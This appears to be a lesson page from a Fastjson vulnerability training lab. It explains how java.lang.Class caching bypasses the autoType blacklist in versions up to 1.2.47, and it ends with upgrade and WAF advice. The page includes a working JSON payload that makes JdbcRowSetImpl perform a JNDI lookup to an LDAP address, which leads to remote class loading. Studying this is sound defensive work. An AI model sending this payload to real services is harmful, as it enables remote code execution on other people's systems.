---
id: jndi-class-bypass
title: JNDI + Class cache bypass
category: AutoType
navLabel: JNDI+Class bypass
navOrder: 8
learnOrder: 11
difficulty: Beginner
affected: "<=1.2.47"
scenario: jndi-class-bypass
versions: <=1.2.47
---

# JNDI + Class cache bypass

## Overview
Use `java.lang.Class` to first cache the target class into Fastjson mappings to bypass the blacklist check; in the second step, use `JdbcRowSetImpl` to trigger JNDI query to achieve remote class loading. Applies to <=1.2.47.

## Principle
- The `checkAutoType` blacklist has been introduced since 1.2.25, but `java.lang.Class` can write the target class into the `mappings` cache;
- When subsequent deserialization hits the cache, the blacklist is skipped and `JdbcRowSetImpl` is instantiated directly;
- Set `dataSourceName` as the LDAP/RMI address, triggering `autoCommit` → `connect()` → `InitialContext.lookup()`.

## Call chain
Click "🔗View call chain" on the upper right to expand it layer by layer: Entrance → Parser → checkAutoType → JdbcRowSetImpl → JNDI sink.

## Payload
```json
{
  "a": {"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},
  "b": {"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1389/Exploit","autoCommit":true}
}
```

## Detection and Repair
Upgrade to 1.2.48+ and enable safeMode; disable autoType; WAF focuses on the combination of `@type` and `dataSourceName`.